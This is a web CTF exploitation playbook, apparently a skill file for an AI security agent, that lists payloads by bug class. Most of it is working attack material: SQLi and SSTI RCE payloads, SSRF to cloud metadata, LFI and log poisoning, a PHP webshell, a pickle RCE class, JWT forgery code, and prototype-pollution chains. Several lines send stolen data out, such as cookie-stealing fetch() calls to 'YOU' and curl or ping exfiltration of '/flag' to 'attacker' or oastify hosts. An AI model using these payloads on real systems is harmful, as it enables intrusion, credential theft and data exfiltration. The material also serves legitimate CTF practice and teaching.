# Web CTF Playbook

Self-sufficient guide for web exploitation CTF challenges. Covers 80%+ of web
CTF patterns with exact solve paths and working payloads. Distinct from
`{plugin_root}/data/blackbox-hunting-playbook.md` (real-world bug bounty).

**Usage:** Recon (S1) -> classify bug family -> jump to technique section ->
follow "Deep dive" link if needed.

---

## 1. First-Pass Recon

### Source code review (most CTF web challenges provide source)

```bash
# Find the flag
grep -rn "flag\|FLAG\|CTF{" . docker-compose.yml .env Dockerfile 2>/dev/null
# Dangerous sinks
grep -rn "eval\|system\|exec\|passthru\|unserialize\|include\|preg_replace.*\/e" . --include="*.php"
grep -rn "eval\|exec\|pickle\.loads\|yaml\.load\|subprocess\|os\.system\|render_template_string" . --include="*.py"
grep -rn "eval\|Function(\|child_process\|vm\.run\|\.merge\|__proto__" . --include="*.js" --include="*.ts"
grep -rn "eval\|system\|exec\|open(\|instance_eval\|send(" . --include="*.rb"
# Routes
grep -rn "app\.\(get\|post\|put\|route\)\|@app\.\|router\." . --include="*.py" --include="*.js"
```

### HTTP recon

```bash
curl -sI http://target/ | grep -i "server\|x-powered-by\|set-cookie\|content-security"
curl -s http://target/ | tee page.html
# Hidden paths
for p in robots.txt .git/HEAD .env admin debug graphql swagger.json .well-known/openid-configuration; do
  code=$(curl -so /dev/null -w "%{http_code}" "http://target/$p")
  [ "$code" != "404" ] && echo "[${code}] /$p"
done
# Alternate methods
for m in GET POST PUT PATCH DELETE TRACE OPTIONS; do
  curl -s -o /dev/null -w "$m -> %{http_code}\n" -X "$m" http://target/
done
# Content-type probing
curl -s http://target/api -H "Content-Type: application/json" -d '{}'
curl -s http://target/api -H "Content-Type: application/xml" -d '<root/>'
```

### Fuzzing and prior art

```bash
python3 {plugin_root}/scripts/ensure-tool.py ffuf
ffuf -u http://target/FUZZ -w /usr/share/wordlists/dirb/common.txt -fc 404
python3 {plugin_root}/scripts/prior-art-query.py \
    --corpus ~/.parvsec/prior-art/ctf-writeups --category web --keyword "<tech>" --top 6
```

### Burp Suite integration (when available)

Two access paths; prefer direct MCP, fall back to subprocess.

**Detection** (lazy - only when you need Collaborator, active scan, or passive results):
1. Call `mcp__burp__get_scanner_issues {"count": 1, "offset": 0}` directly. If it
   returns, use `mcp__burp__*` tools.
2. If unavailable: `python3 {plugin_root}/scripts/burp-health-check.py --json`, then
   `python3 {plugin_root}/scripts/burp-mcp-call.py <tool> '<json>'`.
3. Auto-launch if needed: `bash {plugin_root}/scripts/burp-launcher.sh` (waits 60s).

**Proxy passthrough** - route all HTTP through Burp for free passive scanning:
```bash
curl --proxy http://127.0.0.1:8080 -k http://target/...
```

After recon, check passive findings:
- Direct: `mcp__burp__get_scanner_issues {"count": 50, "offset": 0}`
- Fallback: `python3 {plugin_root}/scripts/burp-mcp-call.py get_scanner_issues '{}'`

**Blind exploitation with Collaborator** (the highest-value Burp capability for CTFs):

Generate an OOB callback subdomain:
- Direct: `mcp__burp__generate_collaborator_payload {"customData": "ctf-blind"}`
- Fallback: `python3 {plugin_root}/scripts/burp-mcp-call.py generate_collaborator_payload '{}'`

Inject the subdomain (e.g. `abc123.oastify.com`) into blind parameters:
```
# Blind SQLi OOB exfil (MySQL):
# ' UNION SELECT load_file(CONCAT('\\\\',flag,'.abc123.oastify.com\\a')) FROM flags-- -
# Blind SQLi OOB exfil (PostgreSQL):
# '; COPY (SELECT flag FROM flags) TO PROGRAM 'curl http://abc123.oastify.com/'||flag-- -
# Blind SSRF: curl --proxy http://127.0.0.1:8080 "http://target/fetch?url=http://abc123.oastify.com/"
# Blind XSS (admin bot): <script>fetch('http://abc123.oastify.com/'+document.cookie)</script>
# Blind cmdi: ; curl http://abc123.oastify.com/$(cat /flag | base64)
# XXE OOB: <!DOCTYPE x [<!ENTITY xxe SYSTEM "http://abc123.oastify.com/?d=file:///flag">]>
```

Check callbacks:
- Direct: `mcp__burp__get_collaborator_interactions {"payloadId": "<from-above>"}`
- Fallback: `python3 {plugin_root}/scripts/burp-mcp-call.py get_collaborator_interactions '{}'`

**Active scan on interesting endpoints** (after manual recon):
- Direct:
  ```
  mcp__burp__send_http1_request {"content": "<raw-request>", "targetHostname": "target", "targetPort": 80, "usesHttps": false}
  mcp__burp__get_scanner_issues {"count": 50, "offset": 0}
  ```
- Fallback:
  ```bash
  python3 {plugin_root}/scripts/burp-mcp-call.py send_http1_request '{"content":"...","targetHostname":"target","targetPort":80,"usesHttps":false}'
  python3 {plugin_root}/scripts/burp-mcp-call.py get_scanner_issues '{}'
  ```

Normalize: `python3 {plugin_root}/scripts/burp-normalizer.py --source mcp --output-dir {output_dir}/findings/`

When Burp is not available, skip this section silently and proceed with manual testing.

---

## 2. SQL Injection

**Recognize:** Login forms, search, SQL errors. Source: string concat into queries.

**Auth bypass:** `' OR 1=1--`, `admin'--`, `" OR ""="`, `' OR 'a'='a`

**UNION extraction:**
```bash
# 1. Column count: ORDER BY N (increment until error)
# 2. Visible columns: id=-1' UNION SELECT 1,2,3,4--
# 3. Tables: UNION SELECT 1,group_concat(table_name),3,4 FROM information_schema.tables WHERE table_schema=database()--
# 4. Data: UNION SELECT 1,flag,3,4 FROM flags--
```

**Blind:** Boolean (`AND 1=1` vs `AND 1=2`), time (`AND SLEEP(5)`), error (`extractvalue(1,concat(0x7e,(SELECT flag FROM flags)))`)

**Filter bypasses:**
```text
Case: SeLeCt       Comments: UN/**/ION      No-space: SELECT(flag)FROM(flags)
Double-URL: %2527   Nested: UNunionION      XML entity: &#x55;&#x4e;&#x49;&#x4f;&#x4e;
Hex: 0x666c6167     Tabs: use \t            Backslash escape: username=\&password= OR 1=1--
```

**sqlmap:**
```bash
python3 {plugin_root}/scripts/ensure-tool.py sqlmap
sqlmap -u "http://target/?id=1" --batch --dbs
sqlmap -u "http://target/?id=1" --batch -D db -T flags --dump
sqlmap -u "http://target/api" --data="p=v" --cookie="s=x" --batch --tamper=space2comment
```

**Advanced:** Second-order (inject in registration, triggers on profile). Column truncation (MySQL VARCHAR + spaces). INSERT ON DUPLICATE KEY UPDATE. `mysql.innodb_table_stats` when `information_schema` blocked.

Deep dive: `{external_skills}/ctf-web/sql-injection.md` (EXIF injection, QR code SQLi, PCRE backtrack WAF bypass, LDAP filter breakout, session variable dual-value)

---

## 3. SSTI (Server-Side Template Injection)

**Recognize:** User input reflected. `{{7*7}}` -> 49. Source: `render_template_string()`, `Template()`.

**Detection decision tree:**
```text
{{7*7}}=49        -> {{7*'7'}}=7777777? Twig : Jinja2
${7*7}=49         -> Freemarker/Mako/Thymeleaf
<%= 7*7 %>=49     -> ERB (Ruby)
#{7*7}=49         -> Pug/Jade (Node.js)
```

**Jinja2 (Python/Flask):**
```python
{{config.__class__.__init__.__globals__['os'].popen('cat /flag').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
# Leak: {{config.items()}}  {{config.SECRET_KEY}}
```

**Twig (PHP):**
```text
Twig 1.x: {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("cat /flag")}}
Twig 3.x: {{['cat /flag']|map('system')|join}}
```

**Mako (Python):** `${__import__('os').popen('cat /flag').read()}`
**ERB (Ruby):** `<%= system('cat /flag') %>` or `<%= Sequel::DATABASES.first[:flags].all %>`
**EJS (Node):** `<%- global.process.mainModule.require('child_process').execSync('cat /flag').toString() %>`
**Go:** `{{.ReadFile "/flag.txt"}}`
**Thymeleaf:** `${T(java.lang.Runtime).getRuntime().exec('cat /flag')}`

Deep dive: `{external_skills}/ctf-web/server-side.md` (Smarty CVE-2017-1000480, Vue.js constructor chain, quote filter bypass)

---

## 4. SSRF

**Recognize:** URL input (webhooks, image fetch, PDF gen). Source: `requests.get(url)`, `curl`, `file_get_contents()`.

**Internal access:** `http://localhost/admin`, `http://127.0.0.1:8080/flag`, `http://0.0.0.0:3000/`

**Cloud metadata:** `http://169.254.169.254/latest/meta-data/` (AWS), `http://metadata.google.internal/computeMetadata/v1/` (GCP), `http://169.254.169.254/metadata/instance` (Azure)

**IP filter bypasses:**
```text
Decimal: 2130706433    Hex: 0x7f000001    Octal: 0177.0.0.1    Short: 127.1
IPv6: [::1]  [::ffff:127.0.0.1]    URL user-info: http://127.0.0.1@attacker.com
Redirect: 302 from attacker -> 127.0.0.1    DNS rebinding: alternating resolution
```

**Protocols:** `file:///flag.txt`, `file:///proc/self/environ`, `gopher://127.0.0.1:6379/_SET%20k%20v` (Redis), `dict://127.0.0.1:6379/CONFIG+SET+dir+/tmp`

For WAF bypass tables: `{plugin_root}/data/blackbox-hunting-playbook.md` Part 2.
Deep dive: `{external_skills}/ctf-web/server-side.md` (Host header SSRF, curl redirect, SNI FTP smuggling), `{external_skills}/ctf-web/server-side-advanced.md` (Docker API SSRF, Gopher to MySQL)

---

## 5. File Inclusion / Path Traversal

**Recognize:** `page=`, `file=`, `template=`, `include=`, `lang=` parameters.

```bash
# Basic LFI
curl "http://target/?page=../../../../etc/passwd"
curl "http://target/?page=....//....//etc/passwd"       # recursive-strip bypass
# PHP filter (source disclosure without execution)
curl "http://target/?page=php://filter/convert.base64-encode/resource=config"
# PHP input (RCE, needs allow_url_include)
curl "http://target/?page=php://input" -d '<?php system("cat /flag"); ?>'
# Data wrapper
curl "http://target/?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCJjYXQgL2ZsYWciKTs/Pg=="
# Null byte (PHP < 5.3.4): ../../../../etc/passwd%00
```

**Targets:** `/etc/passwd`, `/proc/self/environ`, `/var/log/apache2/access.log` (log poisoning), `/flag.txt`, `/app/flag.txt`

**Log poisoning -> RCE:** Inject PHP via User-Agent (`curl -A '<?php system($_GET["c"]); ?>'`), then include the log file with `&c=cat+/flag`.

**Bypasses:** Double encoding (`%252e%252e%252f`), recursive strip (`....//`), backslash (Windows), UTF-8 overlong.

Deep dive: `{external_skills}/ctf-web/server-side.md` (PHP int cast traversal), `{external_skills}/ctf-web/server-side-advanced.md` (Nginx alias traversal)

---

## 6. Command Injection

**Recognize:** System calls with user input (ping, DNS, git, file conversion). Source: `system()`, `exec()`, `popen()`, backticks, `subprocess`.

**Metacharacters:** `; cat /flag`, `| cat /flag`, `|| cat /flag`, `&& cat /flag`, `$(cat /flag)`, `` `cat /flag` ``, `%0acat%20/flag` (newline, often missed)

**Blind:** Time (`; sleep 5`), OOB (`; curl http://attacker/$(cat /flag|base64)`), DNS exfil (`; ping -c1 $(cat /flag).attacker.com`)

**Filter bypasses:**
```text
Space blocked:   ${IFS}  {cat,/flag}  cat</flag
Command blocked: c'a't  c\at  $'\x63\x61\x74'  /bin/ca?
cat blocked:     tac  head  tail  sed -n p  awk '{print}'  rev|rev
```

Deep dive: `{external_skills}/ctf-web/server-side-2.md` (sendmail injection, barcode concatenation, git CLI newline)

---

## 7. XSS (with Admin Bot)

**Recognize:** "Report URL" / admin bot feature. Stored user content. CSP headers.

**Cookie steal:**
```html
<script>fetch('https://YOU/?c='+document.cookie)</script>
<img src=x onerror="fetch('https://YOU/?c='+document.cookie)">
```

**Filter bypasses:** `<ScRiPt>`, `<script>alert`1`</script>`, `<img src=x onerror=alert(1)>`, `<svg/onload=alert(1)>`, `<input onfocus=alert(1) autofocus>`, `<details open ontoggle=alert(1)>`, HTML entities (`alert&#40;1&#41;`)

**CSP bypass:** JSONP on allowed CDN, `<base href=attacker>` (missing base-uri), `<meta http-equiv=refresh content=0;url=attacker>` (bypasses script-src)

**DOM sinks:** `innerHTML`, `eval()`, `document.write()`, `location.href`, `$()`, `.html()`

**Workflow:** Inject exfil payload -> set up listener -> report URL to bot -> collect cookie -> access admin panel.

Deep dive: `{external_skills}/ctf-web/client-side.md` (Shadow DOM, DOM clobbering, jQuery hashchange, request smuggling), `{external_skills}/ctf-web/client-side-advanced.md` (CSP bypasses, CSS exfiltration, postMessage)

---

## 8. JWT Attacks

**Recognize:** Three-dot base64 token. Decode: `echo TOKEN | cut -d. -f2 | base64 -d | jq .`

**alg:none:** Set header `{"alg":"none"}`, empty signature, modify payload claims.

**Weak secret:**
```bash
hashcat -a 0 -m 16500 jwt.txt rockyou.txt
flask-unsign --unsign --cookie 'eyJ...' --wordlist rockyou.txt
flask-unsign --sign --cookie '{"admin":true}' --secret 'found_secret'
```

**RS256->HS256 confusion:** Sign with HS256 using the public key as HMAC secret.
```python
import jwt; forged = jwt.encode({"sub":"admin"}, open('public.pem').read(), algorithm='HS256')
```

**Header injection:** JWK (embed attacker public key in header), JKU (point to attacker JWKS URL), KID path traversal (`../../../dev/null` -> empty key -> sign with `''`), KID SQLi (`' UNION SELECT 'secret' --`).

**JWE forgery:** Five-part token = JWE (encrypted). If public key exposed, encrypt forged claims:
```python
from jwcrypto import jwk, jwe; import json
key = jwk.JWK.from_pem(open('pub.pem','rb').read())
t = jwe.JWE(json.dumps({"role":"admin"}).encode(), recipient=key,
    protected=json.dumps({"alg":"RSA-OAEP-256","enc":"A256GCM"}))
```

Deep dive: `{external_skills}/ctf-web/auth-jwt.md` (balance replay, AES cookie CRC32 swap, unverified signature)

---

## 9. Deserialization

**Recognize:** Base64 blobs in cookies/POST. Source: `unserialize()`, `pickle.loads()`, `ObjectInputStream`, `node-serialize`.

**PHP:** Find classes with `__destruct`/`__wakeup`/`__toString` magic methods. Build POP chain to `system()`/file read. `O:4:"Evil":1:{s:3:"cmd";s:9:"cat /flag";}`

**Python pickle:**
```python
import pickle, base64, os
class RCE:
    def __reduce__(self): return (os.system, ('cat /flag',))
payload = base64.b64encode(pickle.dumps(RCE())).decode()
```
Also: `yaml.load()` without SafeLoader: `!!python/object/apply:os.system ['cat /flag']`

**Java (ysoserial):** Detection: base64 starting with `rO0AB` or hex `AC ED 00 05`. Try gadget chains: CommonsCollections1-7, CommonsBeanutils1, Spring1/2. Blind: URLDNS payload.
```bash
java -jar ysoserial.jar CommonsCollections6 'cat /flag' | base64
```

**Node.js:** `{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('cat /flag')}()"}`

**.NET:** Json.NET with TypeNameHandling: inject `$type` pointing to `Process`.

Deep dive: `{external_skills}/ctf-web/server-side-deser.md` (pickle STOP opcode chaining, XMLDecoder, PHP SoapClient CRLF, Werkzeug SecureCookie)

---

## 10. Prototype Pollution (Node.js)

**Recognize:** Node.js + deep merge on user input. Source: `_.merge()`, `flatnest`, custom recursive merge.

**Vectors:** `{"__proto__":{"isAdmin":true}}` or `{"constructor":{"prototype":{"isAdmin":true}}}`

**Gadgets:** Pug (`Object.prototype.block` AST injection), EJS (`outputFunctionName`), Handlebars (`main`), Happy-DOM (`settings.enableJavaScriptEvaluation` -> VM escape RCE).

**Full chain (flatnest + Happy-DOM):**
```python
# 1. Pollute via circular reference
requests.post(f"{T}/config", json={"x":"[Circular (constructor.prototype)]",
    "x.settings.enableJavaScriptEvaluation":True})
# 2. VM escape: this.constructor.constructor("return globalThis.process")()
#    -> proc.binding("spawn_sync").spawn({file:"/bin/sh",args:[...,"cat /flag*"],...})
```

**Detection:** `grep -E "flatnest|lodash|merge|deep-extend" package.json` (lodash < 4.17.5)

Deep dive: `{external_skills}/ctf-web/node-and-prototype.md` (VM sandbox escape, Lodash to Pug AST injection, flatnest CVE-2023-26135)

---

## 11. Race Conditions

**Recognize:** Balance/credits, single-use codes, registration uniqueness, file upload + validate.

**Use `scripts/race-tester.py` for synchronized burst testing:**
```bash
# Single-use code race
python3 {plugin_root}/scripts/race-tester.py fire \
    --url "http://target/api/redeem" \
    --method POST --concurrency 50 \
    --header "Cookie: session=x" \
    --body '{"code":"SINGLE_USE"}' \
    --check-url "http://target/api/balance"

# Analyze saved results from a previous run
python3 {plugin_root}/scripts/race-tester.py analyze --results /tmp/race-results.json
```

Uses `asyncio.Barrier` for sub-millisecond synchronization with 4 auto-detection
heuristics. Output is structured JSON with timing quality + verdicts.

**Targets:** Double-spend (concurrent transfers), coupon reuse, registration race (overwrite admin), TOCTOU file access.

**Source pattern:** `SELECT...UPDATE` without `FOR UPDATE`, `if not exists -> INSERT` without unique constraint, `os.path.exists() then open()`.

Deep dive: `{external_skills}/ctf-web/server-side-deser.md`

---

## 12. Authentication Bypass

**Mass assignment:** `POST /register -d '{"username":"x","password":"y","admin":true,"role":"admin"}'`
**IDOR:** Change user ID: `/api/user/1` -> `/api/user/2`, `PUT /api/user/1 -d '{"role":"admin"}'`

**PHP type juggling:** Send `{"password":0}` via JSON (0 == any non-numeric string). Array bypass: `password[]=x` (strcmp returns NULL). Magic hashes: `md5("240610708")` = `0e462...` == 0.

**NoSQL injection:**
```bash
curl -X POST http://target/login -H "Content-Type: application/json" \
  -d '{"username":"admin","password":{"$ne":""}}'
# Regex extraction: {"$regex":"^a"}
```

**OAuth:** Missing state -> CSRF. redirect_uri bypass: `/callback/../@attacker.com`, `callback%23@evil.com`. Email subaddressing.

**Session:** `Cookie: role=admin`, `Host: 127.0.0.1`, `X-Forwarded-For: 127.0.0.1`. Flask: `flask-unsign --sign --cookie '{"admin":true}' --secret SECRET`.

Deep dive: `{external_skills}/ctf-web/auth-and-access.md` (NoSQL blind binary search, HAProxy ACL bypass, LLM jailbreak), `{external_skills}/ctf-web/auth-infra.md` (OAuth, SAML, CORS, CI/CD credentials, hash length extension)

---

## 13. XXE

**Recognize:** XML input (SOAP, REST with XML body, DOCX/XLSX/SVG upload).

**Basic:** `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///flag.txt">]><root>&xxe;</root>`

**OOB (blind):** Host DTD on your server with `php://filter/convert.base64-encode`, trigger via `<!ENTITY % xxe SYSTEM "https://YOU/evil.dtd"> %xxe;`

**Via upload:** DOCX (modify `[Content_Types].xml` inside zip), SVG (`<!ENTITY xxe SYSTEM "file:///flag">` in `<text>&xxe;</text>`).

Deep dive: `{external_skills}/ctf-web/server-side-2.md` (OOB DTD, DOCX, SVG via svglib, CairoSVG)

---

## 14. GraphQL / File Upload / Web3

**GraphQL:** Introspection `{__schema{types{name,fields{name}}}}`. Hidden queries/mutations, IDOR via node(), rate limit bypass via batching, string interpolation injection.
Deep dive: `{external_skills}/ctf-web/server-side-2.md`

**File upload -> RCE:** PHP webshell (`<?php system($_GET["c"]); ?>`), extension bypass (`.php5`, `.phtml`, `.phar`), `.htaccess` override (`AddType application/x-httpd-php .jpg`), content-type spoof, polyglot files, null byte (old PHP).
Deep dive: `{external_skills}/ctf-web/server-side-exec.md` (.htaccess, Python .so hijack, ZipSlip, Gogs symlink)

**Web3/Blockchain:** See `{plugin_root}/data/blockchain-ctf-playbook.md`

---

## 15. Source Code Audit Flow

| Language | Dangerous sinks |
|----------|----------------|
| PHP | `eval`, `system`, `exec`, `passthru`, `unserialize`, `include`, `preg_replace /e`, `assert` |
| Python | `eval`, `exec`, `pickle.loads`, `yaml.load`, `subprocess`, `os.system`, `render_template_string` |
| Node.js | `eval`, `Function()`, `child_process`, `vm.runInNewContext`, `require('serialize')` |
| Ruby | `eval`, `system`, `exec`, `open(\|cmd)`, `instance_eval`, `send`, `%x[]` |
| Java | `Runtime.exec`, `ProcessBuilder`, `ObjectInputStream.readObject`, `XMLDecoder`, SpEL |

**Flow:** Map app (framework, routes) -> find the flag (grep) -> identify sinks -> trace user input to sink -> check sanitization -> build exploit.

---

## 16. Flag Locations

```text
Files: /flag.txt /flag /app/flag.txt /home/*/flag* /readflag (binary)
Env:   /proc/self/environ, os.environ['FLAG'], debug config dumps
DB:    tables named flag/flags/secret, seeded challenge content
HTTP:  response headers, /admin, /debug, /console, hidden routes
DOM:   hidden elements, data-* attributes, JS source, source maps, localStorage
```

---

## 17. Recognize and Route

| Signal | Bug | Section |
|--------|-----|---------|
| Login form, SQL error | SQLi | 2 |
| `{{7*7}}` in output | SSTI | 3 |
| URL fetch, webhook, PDF gen | SSRF | 4 |
| `page=`, `file=` param | LFI | 5 |
| Ping, git, system call | Cmd injection | 6 |
| "Report URL", admin bot | XSS | 7 |
| Three-dot base64 token | JWT | 8 |
| Base64 blob, rO0AB | Deserialization | 9 |
| Node.js, deep merge | Proto pollution | 10 |
| Balance, single-use code | Race condition | 11 |
| Registration, role field | Auth bypass | 12 |
| XML input, DOCX/SVG upload | XXE | 13 |
| `/graphql` endpoint | GraphQL | 14 |
| File upload | Upload RCE | 14 |
| Flask session cookie | flask-unsign | 8 |
| PHP `==`, 0e hash | Type juggling | 12 |
| Five-part token | JWE | 8 |

---

## 18. Chain Shapes

```text
Recon -> hidden route -> auth bypass -> file read -> flag
XSS -> admin bot -> cookie steal -> admin panel -> flag
Traversal/upload -> config leak -> secret recovery -> session forge -> flag
SSRF -> metadata -> credential leak -> RCE -> flag
SQLi -> credential bypass -> second-stage SSTI/upload -> flag
Prototype pollution -> template gadget -> VM escape -> RCE -> flag
Source review -> find sink -> trace input -> craft payload -> flag
```

---

## 19. parvsec Integration

```bash
python3 {plugin_root}/scripts/prior-art-query.py \
    --corpus ~/.parvsec/prior-art/ctf-writeups --category web --keyword "sqli|ssti|ssrf|xss" --top 6
python3 {plugin_root}/scripts/ensure-tool.py sqlmap flask-unsign ffuf hashcat
python3 {plugin_root}/scripts/browser-driver.py render http://target --html
python3 {plugin_root}/scripts/ctf-learn.py record-lesson --category web
# WAF bypasses: {plugin_root}/data/blackbox-hunting-playbook.md Part 2
```

---

## External Skill Reference Index

| Technique | File |
|-----------|------|
| SQLi (all variants) | `{external_skills}/ctf-web/sql-injection.md` |
| SSTI, SSRF, PHP tricks | `{external_skills}/ctf-web/server-side.md` |
| XXE, cmd injection, GraphQL | `{external_skills}/ctf-web/server-side-2.md` |
| Code exec, upload, LaTeX | `{external_skills}/ctf-web/server-side-exec.md` |
| Polyglot uploads, parser tricks | `{external_skills}/ctf-web/server-side-exec-2.md` |
| Deserialization, race conditions | `{external_skills}/ctf-web/server-side-deser.md` |
| Advanced SSRF, traversal, Nginx | `{external_skills}/ctf-web/server-side-advanced.md` |
| Docker SSRF, Windows paths | `{external_skills}/ctf-web/server-side-advanced-2.md` |
| WeasyPrint, MongoDB, Gopher | `{external_skills}/ctf-web/server-side-advanced-4.md` |
| XSS, CSRF, cache, DOM, smuggling | `{external_skills}/ctf-web/client-side.md` |
| CSP bypass, Unicode, CSS exfil | `{external_skills}/ctf-web/client-side-advanced.md` |
| Auth bypass, IDOR, NoSQL, LLM | `{external_skills}/ctf-web/auth-and-access.md` |
| JWT, JWE, session forgery | `{external_skills}/ctf-web/auth-jwt.md` |
| OAuth, SAML, CORS, CI/CD | `{external_skills}/ctf-web/auth-infra.md` |
| Prototype pollution, VM escape | `{external_skills}/ctf-web/node-and-prototype.md` |
| Web3/Solidity | `{external_skills}/ctf-web/web3.md` |
| CVE-based techniques | `{external_skills}/ctf-web/cves.md` |
| Field notes (long-form catalog) | `{external_skills}/ctf-web/field-notes.md` |
| WAF bypasses (real-world) | `{plugin_root}/data/blackbox-hunting-playbook.md` Part 2 |
